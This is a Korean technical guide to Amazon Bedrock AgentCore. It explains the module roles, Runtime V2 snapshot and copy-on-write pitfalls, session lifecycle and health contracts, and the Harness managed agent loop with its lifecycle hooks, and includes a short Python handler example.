---
layout: post
title: "Amazon Bedrock AgentCore 기술 가이드: Runtime과 Harness부터 Identity, Gateway, Memory까지"
subtitle: "모듈마다 무엇을 하고 어떻게 돌아가며, 플랫폼이 보장하는 것과 팀이 설계할 것은 무엇인가"
seo_title: "Amazon Bedrock AgentCore 기술 가이드: 동작 원리와 모범 사례"
description: >-
  Amazon Bedrock AgentCore의 Runtime V2 스냅숏, Harness 루프, Identity WAT, Gateway·Cedar Policy, Memory 파이프라인과 서울 리전 VPC·비용 운영 기준을 한 흐름으로 정리합니다.
date: 2026-04-12 12:00:00
modified: 2026-12-28
categories: ["Tech Guides", "Agentic-AI"]
tags: ["AgentCore", "Amazon-Bedrock", "Agentic-AI", "AgentCore-Runtime", "AgentCore-Harness", "Model-Context-Protocol", "Cedar-Policy", "Agent-Identity", "Agent-Memory"]
cover: /assets/images/agentic-ai.jpg
redirect_from:
  - /insights/agentic-ai/2026/04/12/agentcore-harness-engineering-analysis.html
  - /tech-guides/agentic-ai/2026/10/23/strands-agents-sdk-the-agent-loop-hooks-and-production-controls.html
---

*공개(Disclosure): 글쓴이는 AWS(Amazon Web Services)에 소속돼 있으며, 이 글의 해석과 평가는 AWS의 공식 입장이 아닌 개인 의견입니다. 이 글의 모든 제품 기능과 리전·정책 사실은 2026년 12월 기준입니다.*

## TL;DR

- **Amazon Bedrock AgentCore의 핵심 설계 원칙은 인프라 경계의 결정론적 통제입니다.** 모델 프롬프트에 의존하던 세션 격리, 사용자 신원 위임, 도구 인가, 기억 관리, 품질 평가를 독립 모듈로 떼어 내고 필요한 모듈만 골라 붙일 수 있게 구성했습니다.
- **Runtime V2는 배포 시점 VM 스냅숏을 Copy-on-Write(CoW)로 복원합니다.** 빠른 기동과 세션별 격리를 얻는 대신, 스냅숏 전에 만든 난수·시각·전역 `boto3` 클라이언트는 모든 세션에 그대로 복제되므로 세션 키(`SourceSid`)가 필요한 SDK 클라이언트는 반드시 핸들러 안에서 생성해야 합니다.
- **Harness는 Runtime V2 위에서 Strands 기반 관리형 루프를 설정만으로 돌립니다.** 모델 ID와 문맥 정리 전략을 명시해 고정하고, `allowedTools: ["*"]`를 피하며, 비신뢰 호출자의 `model`·`skills`·`tools` 입력은 앱 계층에서 차단해야 합니다.
- **보안 보장은 각 모듈의 전제 조건 안에서만 성립합니다.** Identity는 워크로드–제공자 IAM 범위를 좁혀야 하고, Policy는 Gateway를 지나는 호출만 검사하므로 Runtime 직접 호출 경로를 닫아야 하며, Memory는 `Null` 네임스페이스 우회를 막는 Deny 정책이 필수입니다.
- **서울 리전(`ap-northeast-2`)은 핵심 11개 모듈을 지원합니다.** Web Search·Managed KB·Registry·Payments 4종은 도쿄·싱가포르 멀티 리전 구성이 필요하며, 추론 국외 반출을 막아야 하는 규제 환경이라면 Harness·Memory·Evaluations·Policy 네 곳의 교차 리전 추론(CRIS) 설정을 조정해야 합니다.

## 에이전트 루프 바깥의 운영 인프라와 요청 7단계 흐름

로컬 노트북에서 LLM에 도구 두세 개를 붙여 에이전트 프로토타입을 돌리는 일은 반나절이면 끝납니다. 하지만 이 에이전트를 사내 직원이나 고객 앞에 올리면 모델 정확도보다 운영 인프라 문제가 먼저 벽에 부딪힙니다.

- 사용자 A의 대화 파일이나 파이썬 실행 결과가 사용자 B와 섞이지 않게 어떻게 격리할 것인가
- 직원마다 다른 사내 환불 API나 Google Drive 토큰을 모델 프롬프트에 노출하지 않고 어떻게 전달할 것인가
- 모델이 프롬프트 주입에 속아 1,000달러가 넘는 환불 API를 호출하지 못하게 어디서 결정론적으로 막을 것인가
- 이전 대화의 선호와 사실을 다음 세션으로 넘기고, 운영 중 품질이 떨어졌을 때 어떻게 추적해 개선할 것인가

Amazon Bedrock AgentCore는 이 에이전트 루프 바깥의 운영 인프라를 독립 모듈로 나눠 제공합니다([AgentCore 개요](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/what-is-bedrock-agentcore.html)). 전체를 한꺼번에 도입하지 않고, 이미 운영 중인 EKS·ECS 환경에 Memory나 Code Interpreter, Evaluations처럼 부족한 모듈만 골라 붙일 수도 있습니다.

먼저 본문에서 자주 나오는 핵심 용어 네 가지를 정리합니다. Strands Agents는 AWS가 공개한 오픈소스 Python 에이전트 SDK이며, MCP(Model Context Protocol)는 에이전트와 외부 도구를 연결하는 개방형 프로토콜입니다.

Cedar는 AWS의 오픈소스 권한 정책 언어이고, Dogwood는 Cedar 문법을 유지하면서 세션 내 시간 선후 조건(`when temporal`)과 가드레일 검사를 더한 확장 언어입니다([Policy 핵심 개념](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy-core-concepts.html)). 새 프로젝트 스캐폴딩과 배포에는 `@aws/agentcore` CLI([시작하기](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agentcore-get-started-cli.html))를, 인프라 코드(IaC)에는 CloudFormation과 안정판 CDK L2(`aws-cdk-lib/aws-bedrockagentcore`)를 씁니다.

### 13개(+2 커넥터) 모듈의 역할 지도와 의존성 규칙

| 계층 | 모듈 | 핵심 역할 |
|---|---|---|
| 실행 계층 | Runtime, Harness | 세션별 microVM·EC2 격리 실행(Runtime)과 설정 기반 관리형 Strands 루프(Harness) |
| 신원·관문·정책 | Identity, Gateway, Policy | 인바운드 JWT 검증·토큰 볼트(Identity), 가상 MCP·HTTP 통합 관문(Gateway), 기본 거부 인가(Policy) |
| 기억·작업대 | Memory, Code Interpreter, Browser | 단기 대화 이벤트와 비동기 장기 기억(Memory), 격리 코드 샌드박스·클라우드 브라우저 |
| 관찰·품질 루프 | Observability, Evaluations, Optimization | OpenTelemetry(OTel) 스팬 추적, 온라인·온디맨드·배치 자동 채점, 실패 군집화·구성 번들 A/B 실험 |
| 확장·거버넌스·커넥터 | Web Search·Managed KB *(Gateway 내장 커넥터 2종)*, Registry, Payments | Gateway 타깃으로 붙는 관리형 웹·RAG 검색 커넥터([커넥터](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/gateway-target-connectors.html)), 사내 자산 승인·즉시 격리(Registry), 결제 한도 통제(Payments) |

모듈을 고를 때는 **단독 도입 가능 여부와 선행 의존성**을 먼저 구분해야 합니다.
- **단독 호출 가능(EKS·ECS 앱에서도 바로 결합):** `Memory`, `Code Interpreter`, `Browser`, `Identity`, `Observability`, `Evaluations`는 Runtime이나 Gateway 없이도 SDK로 독립 호출할 수 있습니다.
- **선행 모듈 필수:** `Harness`는 `Runtime V2` 위에서만 동작하고, `Policy`와 내장 커넥터 2종(`Web Search`·`Managed KB`)은 반드시 `Gateway`에 붙여야 작동합니다. `Optimization` A/B 테스트는 `Observability`(OTel 스팬) + `Evaluations` + `Gateway`(트래픽 분할) 세 모듈이 함께 갖춰져야 동작합니다.

### 실행 방식 선택: Harness vs Runtime vs EKS·ECS vs Lambda + Converse

아키텍처 설계에서 가장 먼저 내릴 결정은 "에이전트 루프를 어디에 올릴 것인가"입니다. AgentCore는 관리형 루프(Harness)와 자유 컨테이너 실행(Runtime)을 모두 제공하며, 단순한 요청-응답 에이전트라면 AgentCore 없이 Lambda + Bedrock Converse API만으로 충분한 경우도 많습니다([Harness와 Runtime 비교](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-vs-runtime.html)).

| 비교 축 | AgentCore Harness | AgentCore Runtime | 직접 운영 (EKS · ECS) | Lambda + Bedrock Converse |
|---|---|---|---|---|
| 루프·프레임워크 자유도 | Strands 관리형(설정·훅) | 완전 자유(Strands·LangGraph 등) | 완전 자유 | 완전 자유(짧은 동기 루프) |
| 세션 격리·수명 | 전용 Firecracker microVM(최대 8시간) | microVM 8시간 / EC2 Instances 14일·GPU | 팀이 파드·세션 격리 직접 구현 | 최대 15분, 상태 비저장 |
| 양방향 스트리밍·그래프 | 미지원 | 직접 구현 가능 | 직접 구현 가능 | 스트리밍 응답만 가능 |
| 배포 속도 | 약 4분 스냅숏 빌드 | V2 수 분 스냅숏 빌드 | 팀 CI/CD에 따름 | 수 초 |
| 적합한 워크로드 | 단일 모델 + 도구 루프를 빠르게 운영 | 커스텀 그래프, 장기 세션, GPU·음성 | 기존 쿠버네티스 플랫폼에 모듈만 결합 | 도구 1~2개, 15분 미만 단발성 백엔드 |

실무에서 AgentCore를 쓰지 않는 편이 나은 경우도 분명합니다. 1~2개 사내 API를 호출하고 수십 초 안에 끝나는 단순 챗봇 백엔드라면 Lambda + Converse API가 스냅숏 빌드 시간도 없고 PrivateLink 고정비도 들지 않습니다. 반대로 8시간 장기 세션, 세션별 파일·코드 격리, 사용자 동의 기반 OAuth 위임(3-Legged OAuth, 3LO), 결정론적 도구 정책이 필요해지는 순간부터 AgentCore 모듈의 가치가 커집니다.

### 공통 시나리오 `order_support`의 요청 7단계

이 글 전체에서는 사내 주문 지원 에이전트 `order_support`와 환불 백엔드 `RefundTool` 하나의 시나리오로 모든 모듈을 따라갑니다. 로그인한 직원이 사내 웹 앱에서 *"지난주 환불 요청을 정리해 줘"*라고 물었을 때 요청 하나가 통과하는 7단계 경로입니다.

<a href="/assets/images/agentcore-request-path.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: order_support 요청 하나가 AgentCore를 지나는 7단계 경로">
  <img src="/assets/images/agentcore-request-path.png" alt="요청 하나가 지나는 7단계 경로. 클라이언트가 JWT를 담아 Runtime을 부르면 인바운드 인증, 세션 microVM 배정(V2는 스냅숏 복원과 사용자 고정), 워크로드 액세스 토큰 발급을 거쳐 에이전트 코드에 넘긴다. 에이전트 루프(직접 작성 또는 Harness)는 Memory에서 장기 기억을 읽고 Gateway로 도구를 부르며, Gateway는 인바운드 인증, Dogwood·Cedar Policy 평가, 아웃바운드 자격 증명을 거쳐 타깃 API를 호출한다. 대화는 Memory 이벤트로 기록되고 컨테이너의 ADOT 추적은 CloudWatch를 거쳐 Evaluations가 채점한다." />
</a>

1. 인바운드 인증: 사내 웹 앱이 신원 제공자(IdP)에서 받은 JWT를 `Authorization: Bearer <JWT>` 헤더에 담아 Runtime 엔드포인트로 HTTPS 요청을 보냅니다. Runtime은 등록된 discovery URL, 허용 audience, 허용 client 기준으로 서명과 만료를 검증합니다([microVMs](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-how-it-works.html)). OAuth(JWT) 런타임에서 AWS SDK `InvokeAgentRuntime` 대신 HTTPS를 직접 호출하는 이유는, AWS SDK가 `Authorization` 헤더를 IAM SigV4 서명으로 채워 `Bearer <JWT>`와 충돌하기 때문입니다([API 참조](https://docs.aws.amazon.com/bedrock-agentcore/latest/APIReference/API_InvokeAgentRuntime.html)).
2. 세션 배정과 고정: Runtime은 `X-Amzn-Bedrock-AgentCore-Runtime-Session-Id` 헤더로 같은 세션 요청을 같은 microVM에 라우팅합니다. V2에서는 미리 찍은 스냅숏을 복원하고 JWT의 `iss`·`sub` 사용자에게 세션을 고정해, 다른 직원이 같은 세션 ID를 탈취해 보내도 거부합니다([세션](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-sessions.html)).
3. 워크로드 액세스 토큰(WAT) 발급: 원본 JWT를 에이전트 코드에 그대로 넘기면 다른 에이전트로 재사용되거나 위조될 수 있습니다. 대신 Runtime이 "이 에이전트 + 이 직원" 조합을 AWS가 서명해 보증한 내부 신분증(WAT)으로 `GetWorkloadAccessTokenForJWT`를 통해 바꿔 헤더로 넘깁니다(상세 원리는 Identity 장 참조, [WAT](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/get-workload-access-token.html)).
4. 에이전트 루프 실행: 에이전트는 실행 역할로 Bedrock 모델을 부르고 Memory에서 이 직원의 이전 맥락을 검색합니다. 직접 짠 루프나 관리형 Harness가 이 단계를 담당합니다.
5. Gateway와 Policy 통과: 모델이 `RefundTool___get_refunds` 도구를 고르면 에이전트는 Gateway MCP 엔드포인트로 `tools/call`을 보냅니다. Gateway는 인바운드 인증 뒤 Dogwood·Cedar 정책 엔진으로 기본 거부 평가를 실행하고([Policy 평가 흐름](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/policy-authorization-flow.html)), 통과하면 아웃바운드 자격 증명을 붙여 실제 환불 API를 호출합니다.
6. 대화 기록: 이번 대화 턴을 Memory에 불변 이벤트로 저장합니다. 사실·선호·요약을 뽑는 장기 기억 추출은 그 뒤 백그라운드에서 비동기로 진행됩니다([Memory 유형](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/memory-types.html)).
7. 스트리밍 응답과 비동기 추적·채점: 답변 토큰은 사용자에게 SSE(Server-Sent Events)로 즉시 스트리밍됩니다. 컨테이너에 계측한 ADOT(AWS Distro for OpenTelemetry)는 스팬을 백그라운드로 CloudWatch에 내보내고, Evaluations는 대역 외(out-of-band)로 트레이스를 채점하므로 사용자 응답 지연에 영향을 주지 않습니다([Observability 시작하기](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/observability-get-started.html)).

모듈을 엮을 때 가장 자주 헷갈리는 **여섯 가지 식별자**를 설계 초기에 매핑해 두어야 합니다. 특히 세션 ID가 두 개라는 점에 주목해야 합니다. `runtimeSessionId`는 요청을 같은 microVM으로 보내는 실행 세션 키이고, `x-amzn-bedrock-agentcore-policy-session-id`는 호출자나 에이전트가 Gateway로 따로 실어 보내야 Dogwood 시간 정책이 "방금 `approve_refund`가 통과한 세션에서 `process_refund`가 이어졌는가"를 연결할 수 있는 정책 추적 키입니다.

| 식별자 | 소유 모듈 | 역할과 주의점 |
|---|---|---|
| `runtimeSessionId` (33–256자) | Runtime · Harness | 같은 microVM을 재사용하는 세션 키. V2에서는 첫 호출 사용자에게 고정 |
| `actorId` | Memory | 기억 주체 식별자. 반드시 검증된 JWT의 `sub` 등에서 추출(기본값 폴백 금지) |
| `Workload Identity` | Identity | 계정·리전 내 에이전트·게이트웨이 고유 신원. 사용자 신원과 결합해 WAT 발급 |
| `x-amzn-bedrock-agentcore-policy-session-id` | Gateway Policy | Dogwood 시간 정책(`when temporal`)이 선행 도구 응답을 추적하는 세션 키 |
| `Namespace` | Memory | 장기 기억의 논리 경로(`/users/{actorId}/preferences/` 등). IAM 조건 키와 연동 |
| `Trace ID` / `Span ID` / W3C `baggage` | Observability · A/B | 요청 1회와 개별 도구 호출을 묶고, W3C 표준 전파 헤더(`baggage`)로 Gateway A/B 실험 변형을 전달 |

## Runtime V2 스냅숏과 세션 격리의 숨은 함정

Runtime의 핵심은 단순한 서비스 계약입니다. 어떤 프레임워크나 모델을 쓰든 컨테이너가 정해진 포트에서 `/invocations`와 `/ping`에 응답하면 AgentCore가 세션별 격리 환경을 띄워 줍니다([Runtime 개요](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agents-tools-runtime.html)).

컴퓨트 유형은 두 가지입니다. 세션마다 전용 Firecracker microVM을 띄우는 microVMs와, 14일 장기 세션·GPU(`g5`, `g6e`, `g7`, `inf2` 등)·다중 에이전트 파일 공유가 필요할 때 고객 계정의 관리형 EC2 인스턴스를 쓰는 Instances입니다([컴퓨트 유형](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-compute-how-it-works.html); [Instances](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-instances-how-it-works.html)).

런타임 코드를 배포할 때마다 올라가는 불변 배포 번호(1, 2, 3...)와 달리, V1과 V2는 microVM을 기동하는 플랫폼 세대입니다. 2026년 11월부터 서울을 포함한 주요 리전에서 새 런타임은 기본으로 V2로 생성됩니다([V2 기본 전환 발표](https://aws.amazon.com/about-aws/whats-new/2026/11/new-agentcore-runtime-default/)).

| 항목 | microVMs V1 | microVMs V2 (기본값) | Instances |
|---|---|---|---|
| 세션 시작 방식 | 사전 기동 풀 또는 콜드 부팅 | 배포 시 찍은 불변 스냅숏에서 CoW 즉시 복원 | 첫 호출 시 EC2 프로비저닝 |
| 배포·업데이트 소요 | 수 초 | 수 분(스냅숏 빌드) | 인스턴스 구성에 따름 |
| 최대 세션 수명 / 이미지 | 8시간 / 2 GB | 8시간 / 10 GB | 14일 / EBS 영속 볼륨 |
| CPU 아키텍처 | ARM64 | ARM64(기본), x86_64(서울 포함, 생성 후 변경 불가) | x86_64, ARM64 |
| 세션 고정 · 워밍업 훅 | 미지원 | 기본 켜짐 · 지원 | 미지원 |

세 컴퓨트의 실질적 선택 트레이드오프는 명확합니다. **V1**은 배포가 수 초로 빠르지만 새 세션마다 무거운 파이썬 임포트 콜드 스타트를 치르고 이미지가 2 GB로 묶여 기본값에서 밀려났습니다. **V2(기본값)**는 배포 시 전체 부팅·워밍업·VM 메모리 동결·스냅숏 배포 때문에 수 분이 걸리는 대신, 실사용 시 복원이 빠르고 10 GB 이미지와 사용자 세션 고정을 지원해 8시간 이내 대화형 웹·업무 에이전트에 가장 알맞습니다. **Instances**는 EC2 프로비저닝 지연과 시간당 EC2+관리비가 들고 V2 스냅숏 CoW·세션 고정이 없지만, 14일 장기 세션·GPU 로컬 추론·다중 에이전트 EBS 파일 공유가 필요할 때 선택합니다.

### Firecracker V2 스냅숏과 Copy-on-Write 복원이 만드는 5가지 버그

V2가 무거운 파이썬 라이브러리와 에이전트 런타임을 몇 초 만에 띄우는 비결은 배포 시점의 상태 동결과 운영체제 `fork()`와 닮은 **Copy-on-Write(CoW)** 메모리 공유입니다. 런타임을 만들거나 업데이트하면 AgentCore는 컨테이너를 한 번 띄워 먼저 `GET /ping`이 `2xx Healthy`를 반환할 때까지 기다린 뒤 두 단계 워밍업을 실행합니다([라이프사이클 훅](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-lifecycle-hooks.html)).

- **`memory` 단계 워밍업(스냅숏 직전):** Strands SDK, NumPy, 토크나이저 같은 무거운 파이썬 라이브러리를 미리 임포트해 RAM에 올립니다. 직후 AgentCore가 VM 메모리·CPU 레지스터·열린 파일 디스크립터를 불변 스냅숏으로 동결합니다.
- **`disk` 단계 워밍업(스냅숏 직후):** RAM 스냅숏 용량을 불리지 않으면서 디스크에 필요한 파일 블록만 미리 캐시한 뒤 `READY` 상태로 전환합니다(`memory`·`disk` 워밍업 훅 `@app.warmup` 합계 120초 한도).

이후 새 세션 A와 B가 들어오면 두 microVM은 메모리를 통째로 복사하지 않고 동결된 RAM 페이지를 읽기 전용으로 함께 가리켜 즉시 기동합니다. 세션 A가 특정 메모리 주소에 실제로 값을 쓸 때만 Firecracker가 세션 A 전용의 새 메모리 페이지를 할당해 분기하므로(CoW), 실행 중 메모리는 완벽히 격리됩니다([V2 최적화](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-v2-optimize.html)).

**문제는 공유가 아니라 "동일한 동결 초기값의 복제"**입니다. 스냅숏 전에 만들어진 상태는 모든 세션이 똑같은 복사본으로 물려받습니다.

<a href="/assets/images/agentcore-v2-snapshot-cow.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: Runtime V2 Firecracker 스냅숏과 Copy-on-Write 복원 원리">
  <img src="/assets/images/agentcore-v2-snapshot-cow.png" alt="Runtime V2 스냅숏과 Copy-on-Write 복원 도식. 배포 시 컨테이너가 부팅돼 먼저 GET /ping Healthy를 통과한 뒤 memory 워밍업, VM 불변 스냅숏 동결, disk 워밍업을 거쳐 READY가 되고, 세션 A와 세션 B는 같은 스냅숏에서 CoW로 복원되되 실행 중 쓰기는 격리된다. 오른쪽 상자는 모듈 전역·워밍업 단계에 두어도 안전한 상태와 핸들러 안에서 새로 만들어야 하는 상태의 황금 분할을 정리한다." />
</a>

실제 장애로 가장 자주 터지는 `SourceSid` 사례를 Firecracker **MMDS 자격 증명 주입 시점**으로 따라가 보겠습니다. `order_support`가 세션별 S3 폴더(`s3://refund-attachments/${aws:AgentCoreRuntimeSourceSid}/`)만 읽도록 IAM 정책을 걸어 두었다고 가정해 봅시다.

- 실패하는 코드: 스냅숏을 찍는 배포 시점에는 아직 어떤 사용자 세션도 존재하지 않습니다. 파일 최상단(모듈 전역)에서 `s3 = boto3.client("s3")`를 만들면 세션 없는 배포 시점 자격 증명 상태가 스냅숏 안에 얼어붙습니다. 나중에 CoW 복원 뒤 Firecracker의 MMDS가 `aws:AgentCoreRuntimeSourceSid`와 `aws:AgentCoreRuntimeSourceArn`이 찍힌 세션 전용 STS 자격 증명을 주입해 주어도, 전역 클라이언트는 얼어붙은 옛 자격을 재사용하므로 S3가 Alice와 Bob의 요청을 모두 AccessDenied로 거절합니다.
- 올바른 코드: 아래처럼 세션 키가 필요 없는 `bedrock-runtime`만 전역에 두고, 세션별 S3 경로 제한을 쓰는 클라이언트는 요청 핸들러 안에서 새 `boto3.Session().client("s3")`로 생성해야 MMDS에서 세션 스코프 자격 증명을 새로 받아 옵니다.

같은 원리로 네 가지 상태도 반드시 핸들러 안에서 새로 만들어야 합니다.

1. 난수(PRNG) 충돌: 스냅숏 전에 시드된 `random`·`Math.random()` 의사난수 생성기(PRNG)는 모든 세션에서 같은 수열을 냅니다. 토큰과 비밀값은 핸들러 안에서 `secrets`·`os.urandom()`으로 만들고, 컨테이너 이미지에는 복원 뒤 자동 재시드하는 AWS-LC나 snapshot-safe OpenSSL을 설치합니다.
2. 얼어붙은 시각: 모듈 임포트 시점에 잰 시각과 `time.monotonic()` 기준점은 스냅숏 시점에 멈춰 있으므로 경과 시간 측정은 핸들러 안에서 시작합니다.
3. 얼어붙은 TCP 소켓과 커넥션 풀: 스냅숏 때 열려 있던 TCP 소켓은 복원 뒤 원격 서버 입장에서는 이미 끊겼거나 동일한 출발 포트·시퀀스 상태를 복제한 채로 남아 있어, 커넥션 리셋이나 새 포트 바인딩 충돌이 일어납니다.
4. 오래된 도구 목록과 브라우저 TLS 상태: Gateway 도구 목록이나 헤드리스 브라우저는 스냅숏 전에 캐시·기동하지 말고 세션 안에서 조회·생성합니다.

```python
import boto3
from strands import Agent
from bedrock_agentcore.runtime import BedrockAgentCoreApp

app = BedrockAgentCoreApp()
bedrock = boto3.client("bedrock-runtime")  # 세션 키 불필요: 스냅숏 전에 생성해 재사용

@app.entrypoint
async def invoke(payload, context):
    session_id = getattr(context, "session_id", None)
    if not session_id:
        raise ValueError("Missing runtime session_id")
    # 세션별 S3 경로 제한(aws:AgentCoreRuntimeSourceSid)이 필요하면 핸들러 안에서 새 Session 생성
    s3 = boto3.Session().client("s3")
    agent = _build_order_support_agent(session_id, bedrock, s3)
    async for event in agent.stream_async(payload["prompt"]):
        yield event

if __name__ == "__main__":
    app.run()  # 컨테이너 환경(DOCKER_CONTAINER 또는 /.dockerenv)에서 0.0.0.0 바인딩
```

### 세션 수명주기와 프로토콜·헬스 계약

컨테이너는 프로토콜별 기본 포트에 `0.0.0.0`으로 바인딩해야 합니다([서비스 계약](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-service-contract.html)). 기본 포트는 일반 HTTP 및 AG-UI(프런트엔드 스트리밍 프로토콜)가 `8080`, MCP가 `8000`, A2A(Agent-to-Agent 에이전트 간 협업 프로토콜)가 `9000`입니다.

`/ping` 헬스 체크는 `Healthy` 또는 작업 중임을 뜻하는 `HealthyBusy`를 돌려줍니다. 응답을 먼저 돌려보낸 뒤 백그라운드 작업이 남는 경우, 일반 `asyncio.create_task()`만 띄우면 `/ping`이 `Healthy`를 반환해 Runtime이 작업 도중 microVM을 유휴 종료해 버릴 수 있으므로 반드시 `app.add_async_task()`와 `app.complete_async_task()`로 작업 중 상태를 알려야 합니다([장기 실행 가이드](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-long-run.html)).

특히 `/ping`의 `time_of_last_update`에 매번 현재 시각을 넣으면 플랫폼이 상태가 계속 바뀌는 것으로 오인해 유휴 타임아웃을 발동하지 못합니다. 상태가 실제로 전환될 때만 갱신해야 합니다. 컨테이너가 4xx·5xx를 반환하면 호출자는 HTTP 424 `RuntimeClientError`를 받으므로 실제 오류 원인은 CloudWatch 로그에서 확인합니다.

<a href="/assets/images/agentcore-runtime-session.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: Runtime 세션의 Active·Idle·Stopped 상태 전이">
  <img src="/assets/images/agentcore-runtime-session.png" alt="Runtime 세션 상태 전이 도식. 첫 호출로 Active가 되고 유휴 시 Idle로 전환되며, idleRuntimeSessionTimeout(기본 900초) 초과, maxLifetime(기본 28800초) 도달, StopRuntimeSession 호출, 헬스 체크 실패 시 Stopped로 종료된다. 같은 세션 ID로 재호출하면 V2는 스냅숏에서 새 microVM을 복원하고, 세션 스토리지·EFS·S3 Files는 종료 뒤에도 유지된다." />
</a>

세션이 `Stopped`로 끝나면 메모리와 로컬 디스크는 지워집니다. 참고로 Runtime V2는 턴 사이에 120초 유휴 상태가 이어지면 미사용 RAM 페이지를 회수해 메모리 과금을 줄이되, 세션 자체는 `idleRuntimeSessionTimeout`(기본 900초)에 도달할 때까지 살려 둡니다. 파일을 이어 쓰려면 세션 스토리지(프리뷰, 세션당 1 GB), VPC 모드의 EFS·S3 Files, 또는 V2 전용 S3 버킷 마운트를 붙이고([파일 시스템](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-filesystem-configurations.html)), 대화 상태는 Memory에 보관합니다.

운영 배포 시에는 제어 플레인(`bedrock-agentcore-control`)에서 `prod` 같은 커스텀 엔드포인트를 특정 숫자 버전(`"2"`)에 고정해 두고 검증 후 `"3"`으로 옮겨 무중단 전환과 즉시 롤백을 구성합니다([버전과 엔드포인트](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agent-runtime-versioning.html)).

사내 DB나 사설 API에 접근할 때는 `networkMode: "VPC"`를 지정합니다([VPC 구성](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agentcore-vpc.html)). 2026년 6월 30일부터는 Firecracker 메타데이터 서비스의 토큰 기반 보호인 MMDSv2(MicroVM Metadata Service v2, EC2의 IMDSv2에 해당)가 필수입니다. 따라서 `metadataConfiguration.requireMMDSV2: true`와 최소 권한 실행 역할을 반드시 설정해야 합니다([Runtime 보안 모범 사례](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/runtime-security-best-practices.html)). 서울 리전의 구체적인 서브넷과 VPC 엔드포인트 구성은 뒤의 서울 프로덕션 토폴로지 장에서 도식과 함께 다룹니다.

## Harness 관리형 루프의 상태 머신과 운영 가드레일

`order_support`가 단일 모델로 도구를 골라 쓰는 구조라면 컨테이너와 Strands 루프를 직접 유지하는 대신 AgentCore Harness에 맡길 수 있습니다([Harness 개요](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness.html)).

Harness는 Runtime V2 microVM 위에서 Strands 기반 에이전트 루프를 설정 필드만으로 구동하며 서울 리전에서도 쓸 수 있습니다([지원 리전](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/agentcore-regions.html)).

### 5단계 상태 머신, 4개 라이프사이클 훅, 그리고 2턴 인라인 승인 흐름

Harness 내부는 다섯 단계 상태 머신(1. 호출 및 `before_invocation` 훅 → 2. 문맥 정리와 스킬 지연 로딩 → 3. 모델 호출 → 4. 도구 실행 분기 → 5. 종료 및 `after_invocation` 훅)으로 순환합니다. 스킬 지연 로딩은 메타데이터를 먼저 적재하고 필요할 때만 본문을 불러옵니다([스킬](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-skills.html)).

Bedrock 모델은 프롬프트 캐싱이 자동 적용되고 OpenAI·Gemini·LiteLLM 제공자도 설정으로 연결할 수 있습니다([모델과 지침](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-models.html)).

<a href="/assets/images/agentcore-harness-loop.png" class="glightbox" data-gallery="agentcore-guide" data-glightbox="title: AgentCore Harness 관리형 루프 상태 머신과 4개 라이프사이클 훅, 인라인 승인 흐름">
  <img src="/assets/images/agentcore-harness-loop.png" alt="AgentCore Harness 상태 머신 도식. InvokeHarness 요청이 Hook 1(before_invocation), 문맥 정리와 스킬 지연 로딩, 모델 호출 루프를 거친다. 모델이 도구를 요청하면 경로 A(내장·Gateway·원격 MCP·Browser·Code Interpreter·Connections)는 Hook 2(before_tool_call), 실행, Hook 3(after_tool_call)을 거쳐 루프로 돌아가고, 경로 B(inline_function)는 Hook 2 실행 뒤 stopReason: tool_use로 스트림을 멈춰 클라이언트가 사람 승인을 받아 같은 세션 ID로 toolResult를 보내면 Hook 3을 거쳐 다시 모델 호출 루프로 돌아간다. 종료 시 Hook 4(after_invocation)가 호출된다." />
</a>

Harness는 호출 전체와 도구 실행을 감싸는 네 개의 라이프사이클 훅을 제공합니다([라이프사이클 훅](https://docs.aws.amazon.com/bedrock-agentcore/latest/devguide/harness-lifecycle-hooks.html)). 훅 타깃은 `allow`·`deny` 판정을 반환하는 동기 Lambda와 감사·알림을 비동기로 받는 SNS·EventBridge 두 방식을 지원합니다. 각 훅의 실무 쓰임새와 동기 Lambda가 `deny`를 반환할 때의 동작 차이는 다음과 같습니다.

- **`before_invocation`:** 호출 진입 시점에 LLM 토큰을 쓰기 전 입력 검증과 사전 차단을 수행합니다(`deny` 시 `hook_stopped`로 요청을 즉시 중단하며, 본문 치환이나 인라인 PII 마스킹은 수행하지 않습니다).
- **`before_tool_call`:** 도구 실행 직전 가드입니다. `deny`를 반환하면 **그 도구 호출 하나만 건너뛰고 거부 사유를 모델에 돌려주어 루프를 계속**합니다(모델이 다른 대안 도구를 고르거나 사용자에게 설명하며 복구할 수 있습니다).
- **`after_tool_call`:** 도구 실행 직후 가드입니다. 이미 외부 도구가 실행돼 오염되거나 민감한 결과가 돌아온 시점이므로, `deny`를 반환하면 모델이 그 오염 데이터를 보고 추가 추론·유출하지 못하도록 결과를 남긴 채 `hook_stopped`로 **세션 턴을 즉시 종료**합니다.
